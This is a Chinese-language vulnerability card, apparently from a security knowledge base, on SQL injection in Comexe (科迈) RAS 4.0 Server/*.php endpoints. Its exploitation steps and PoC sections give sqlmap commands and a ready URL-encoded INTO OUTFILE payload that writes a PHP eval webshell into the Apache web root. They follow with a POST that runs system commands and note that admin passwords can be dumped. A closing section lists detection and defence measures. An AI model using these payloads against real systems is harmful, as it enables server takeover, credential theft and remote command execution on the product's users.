---
id: web-generic-sqli-comexe-ras-server-php-outfile-webshell
title: 科迈 RAS 4.0 Server/*.php 多处 SQL 注入：GET 参数经 COM 组件直拼 SQL，INTO OUTFILE 写 webshell 到 Apache 目录
type: scenario
domain: web
path: web/generic/sqli
technique: comexe-ras-server-php-com-sqli-outfile-webshell
tags:
- php
- sqli
- comexe
- outfile
- webshell
- apache
- windows
cve: []
severity: critical
confidence: high
affected_versions: 科迈 RAS 4.0（原文审计版本）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V898
  verified_at: '2026-11-17T10:22:33+08:00'
  notes: 已对照原文与截图核对：图03 IDA sprintf 拼接 Select U.*,M.* From RasUserMng U,rasuser M Where U.Id=M.ID AND U.ID=%s；图04 CmxCheckBind.php（a/b/c/d/from 传 ChangePassword）、图05 CmxBindMachine.php（m/a 等，str_replace |YJ|/|YJJ|)、图06 CmxUserMap_1.php（a/b/c 传 CheckUser）、图07 CmxGetLoginType.php（a 经 urldecode 传 ListAllUserInfo 并回显 Password/usingKey）均与卡片一致；原文 INTO OUTFILE payload、aa.php 路径与解码 <?php @eval(['X']);?> 一致。修正凭证回显端点归属：ListAllUserInfo/Password 回显在 CmxGetLoginType.php 而非 CmxUserMap_1.php（原卡误标）。affected_versions 保留 RAS 4.0（原文审计版本）。dedup 判 new。
url: /docs/web/generic/sqli/web-generic-sqli-comexe-ras-server-php-outfile-webshell/
draft: false
kb_aliases:
- 科迈 RAS SQL注入
- CmxCheckBind.php 注入
- CmxBindMachine.php 注入
- CmxGetLoginType.php INTO OUTFILE
- RasLoginUsrMng COM 注入
---

## 一句话结论

科迈 RAS 4.0 的多个 `Server/*.php` 接口（如 `CmxCheckBind.php`、`CmxBindMachine.php`、`CmxUserMap_1.php`、`CmxGetLoginType.php`）把 GET 参数经 `|YJ|`/`|YJJ|` 等简单替换后直接传入 PHP COM 组件 `RasLoginUsrMng`，后端以 `sprintf` 拼接 SQL 执行；尤其 `CmxGetLoginType.php` 的 `a` 参数可注入 `LIMIT 0,1 INTO OUTFILE '<web目录>/aa.php' LINES TERMINATED BY 0x...`，把一句话木马写入 Apache 站点目录 Getshell。

## 原理

- **PHP 层**：`Server/CmxCheckBind.php` 等文件直接 `$_GET["a"]`/`$sUserName = $_GET["a"]` 取值，仅做 `str_replace("|YJ|","&")`、`str_replace("|YJJ|","#")`、`unescape/urldecode` 等字符还原，没有任何 SQL 风险过滤，然后调用 `$g_RasLoginUsrMng->GetUsrMngID($sUserName)`、`CheckUser(...)`、`ListAllUserInfo(...)`、`ChangePassword(...)`。
- **COM 组件层**：`RasLoginUsrMng.RasLoginUsrMngObject` 为二进制 COM 实现；IDA 中可见 `sprintf(Buffer, "Select U.*,M.* From RasUserMng U,rasuser M Where U.Id = M.ID AND U.ID = %s", v6)`——参数直接拼进 SQL 文本后交给数据库，无预编译、无转义。
- **注入面**：与数据库交互的 PHP 文件几乎都可注入，`CmxCheckBind.php?a=1&b=2&c=3&d=4&from=5`、`CmxBindMachine.php?m=1&b=2&a=3&c=4`、`CmxUserMap_1.php?a=a&b=b&c=c` 均被 sqlmap 证实（`--level 5 --risk 3`）。
- **写马条件**：数据库账号对目标目录有写权限，且路径为 Web 可访问目录。Windows 下 The `INTO OUTFILE` 支持绝对路径；原文把内容写入 `C:/Program Files (x86)/Comexe/RasMini/rasweb/Apache2/htdocs/smarty-2.6.19/Server/aa.php`，用 `LINES TERMINATED BY/**/0x3C3F70687020406576616C28245F504F53545B2758275D293B3F3E` 指定文件内容为 `<?php @eval($_POST['X']);?>`（十六进制绕过引号/过滤）。
- **凭证越权前置**：`CmxGetLoginType.php` 的 `ListAllUserInfo` 还会回显 `Password`/`usingKey` 等敏感字段（图07），注入本身即可直接拖取管理员口令。

## 触发条件

- 科迈 RAS 4.0，`Server/*.php` 接口可从网络访问（默认 8088 等端口，原文 `http://target:8088/Server/...`）。
- 数据库使用可写文件、且 Web 目录对数据库进程可写（写 webshell 的条件；纯数据窃取不需要）。
- 无 WAF 拦截 SQL 关键字（原文直接 sqlmap 注入成功）。

## 利用步骤

1. 定位入口：访问 `/Server/CmxCheckBind.php?a=1&b=2&c=3&d=4&from=5` 等接口，观察报错/响应差异。
2. 用 sqlmap 确认注入：`python3 sqlmap.py -u "http://target:8088/Server/CmxCheckBind.php?a=1&b=2&c=3&d=4&from=5" --level 5 --risk 3`；对 `CmxBindMachine.php`、`CmxUserMap_1.php` 同样测试。
3. 数据窃取：`CmxGetLoginType.php` 的 `ListAllUserInfo($sUserName)` 会回显密码与 usingKey，可直接读取；也用 sqlmap 拖库拿管理员凭据。
4. 写 webshell：对 `CmxGetLoginType.php` 的 `a` 参数注入 `INTO OUTFILE` 指向可写的 Web 目录，内容用十六进制写入一句话。
5. 访问写出的 `aa.php`，POST `X=system('whoami');` 验证命令执行。

## PoC

注入入口（GET，需要 URL 编码）：

```text
/Server/CmxCheckBind.php?a=1&b=2&c=3&d=4&from=5
/Server/CmxBindMachine.php?m=1&b=2&a=3&c=4
/Server/CmxUserMap_1.php?a=a&b=b&c=c
```

INTO OUTFILE 写马（CmxGetLoginType.php，原文 payload）：

```text
http://target:8088/Server/CmxGetLoginType.php?a=admin%27%20LIMIT%200%2C1%20INTO%20OUTFILE%20%27C%3A%2FProgram%20Files%20%28x86%29%2FComexe%2FRasMini%2Frasweb%2FApache2%2Fhtdocs%2Fsmarty-2.6.19%2FServer%2Faa.php%27%20LINES%20TERMINATED%20BY/**/0x3C3F70687020406576616C28245F504F53545B2758275D293B3F3E--%20-
```

写入内容解码：

```text
<?php @eval($_POST['X']);?>
```

访问与利用：

```text
http://target:8088/smarty-2.6.19/Server/aa.php
POST X=system('whoami');
```

## 变体与关联

- 同类注入点还有很多（原文明确「几乎与数据交互的地方均可注入」），sqlmap 跑出的注入类型/回显方式可能各异。
- 同产品其它入口：硬编码管理员密码见 [[web-php-framework-comexe-ras4-hardcoded-admin-password]]；Cookie 越权见 [[web-generic-auth-cookie-comexe-ras-admin-cookie-auth-bypass]]。
- 变体：若数据库低权限或无 FILE 权限，可退回纯数据窃取（CmxUserMap_1.php 直接回显凭据）或报错注入。

## 检测与防御

- 检测：`Server/*.php` 请求参数出现 SQL 关键字（`INTO OUTFILE`、`LIMIT`、十六进制串）、sqlmap UA；Web 目录出现新 `.php` 文件；数据库账号 FILE 权限被滥用。
- 防御：参数化查询/预编译（COM 层同样适用）；PHP 层白名单校验参数；数据库账号降权（撤销 FILE）；Web 目录与数据库进程隔离；升级厂商修复版本；WAF 拦截注入特征。
